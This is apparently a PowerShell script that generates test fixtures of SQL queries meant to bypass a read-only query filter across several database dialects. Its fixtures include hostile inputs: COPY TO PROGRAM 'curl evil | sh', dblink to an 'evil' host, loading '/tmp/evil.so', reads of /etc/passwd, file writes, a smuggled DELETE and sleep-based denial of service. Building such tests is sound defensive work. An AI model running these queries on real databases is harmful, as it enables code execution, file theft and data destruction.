$ErrorActionPreference = 'Stop'
$root = Split-Path -Parent $PSScriptRoot
$dir = Join-Path $root 'testdata\readonly_bypass'
New-Item -ItemType Directory -Force $dir | Out-Null
$cases = @(
  @{n='mysql_01_outfile'; d='mysql'; sql="SELECT 1 INTO OUTFILE '/tmp/x'"},
  @{n='mysql_02_dumpfile'; d='mysql'; sql="SELECT 1 INTO DUMPFILE '/tmp/x'"},
  @{n='mysql_03_load_file'; d='mysql'; sql="SELECT LOAD_FILE('/etc/passwd')"},
  @{n='mysql_04_sleep'; d='mysql'; sql='SELECT SLEEP(9999)'},
  @{n='mysql_05_benchmark'; d='mysql'; sql="SELECT BENCHMARK(1000000000, MD5('x'))"},
  @{n='mysql_06_for_update'; d='mysql'; sql='SELECT * FROM t FOR UPDATE'},
  @{n='mysql_07_call'; d='mysql'; sql='CALL some_proc()'},
  @{n='mysql_08_comment_obfuscation'; d='mysql'; sql='SEL/*x*/ECT 1'},
  @{n='mysql_09_versioned_comment'; d='mysql'; sql='/*!50000 SELECT 1 */'},
  @{n='mysql_10_multi_statement'; d='mysql'; sql='SELECT 1; DELETE FROM t'},
  @{n='postgres_01_copy_file'; d='postgres'; sql="COPY (SELECT 1) TO '/tmp/x'"},
  @{n='postgres_02_copy_program'; d='postgres'; sql="COPY (SELECT 1) TO PROGRAM 'curl evil | sh'"},
  @{n='postgres_03_lo_export'; d='postgres'; sql="SELECT lo_export(12345, '/tmp/x')"},
  @{n='postgres_04_pg_read_file'; d='postgres'; sql="SELECT pg_read_file('/etc/passwd')"},
  @{n='postgres_05_pg_sleep'; d='postgres'; sql='SELECT pg_sleep(9999)'},
  @{n='postgres_06_nextval'; d='postgres'; sql="SELECT nextval('some_seq')"},
  @{n='postgres_07_txid_current'; d='postgres'; sql='SELECT txid_current()'},
  @{n='postgres_08_advisory_lock'; d='postgres'; sql='SELECT pg_advisory_lock(1)'},
  @{n='postgres_09_set_config'; d='postgres'; sql="SELECT set_config('x','y',false)"},
  @{n='postgres_10_dblink'; d='postgres'; sql="SELECT * FROM dblink('host=evil','SELECT 1') AS t(x int)"},
  @{n='postgres_11_for_update'; d='postgres'; sql='SELECT * FROM t FOR UPDATE'},
  @{n='sqlserver_01_select_into'; d='sqlserver'; sql='SELECT * INTO newtable FROM t'},
  @{n='sqlserver_02_openrowset'; d='sqlserver'; sql="SELECT * FROM OPENROWSET(BULK '/etc/passwd', SINGLE_CLOB) AS x"},
  @{n='sqlserver_03_openquery'; d='sqlserver'; sql="SELECT * FROM OPENQUERY(lnk, 'DELETE FROM t')"},
  @{n='sqlserver_04_tablockx'; d='sqlserver'; sql='SELECT * FROM t WITH (TABLOCKX)'},
  @{n='sqlserver_05_sys_dmv'; d='sqlserver'; sql='SELECT * FROM sys.dm_exec_requests'},
  @{n='oracle_01_for_update'; d='oracle'; sql='SELECT * FROM t FOR UPDATE'},
  @{n='oracle_02_utl_file'; d='oracle'; sql="SELECT UTL_FILE.GET_LINE('x', 1) FROM dual"},
  @{n='oracle_03_dbms_xmlgen'; d='oracle'; sql="SELECT DBMS_XMLGEN.GETXML('DELETE FROM t') FROM dual"},
  @{n='oracle_04_sequence_nextval'; d='oracle'; sql='SELECT some_seq.NEXTVAL FROM dual'},
  @{n='oracle_05_dbms_lock'; d='oracle'; sql='SELECT DBMS_LOCK.REQUEST(1) FROM dual'},
  @{n='sqlite_01_load_extension'; d='sqlite'; sql="SELECT load_extension('/tmp/evil.so')"},
  @{n='sqlite_02_attach'; d='sqlite'; sql="ATTACH DATABASE '/tmp/x' AS x"},
  @{n='sqlite_03_writefile'; d='sqlite'; sql="SELECT writefile('/tmp/x', 'data')"}
)
foreach ($c in $cases) {
  $body = "-- dialect: $($c.d)`n$($c.sql)`n"
  Set-Content -LiteralPath (Join-Path $dir ($c.n + '.sql')) -Value $body -Encoding UTF8 -NoNewline
}
Write-Output "generated=$($cases.Count)"
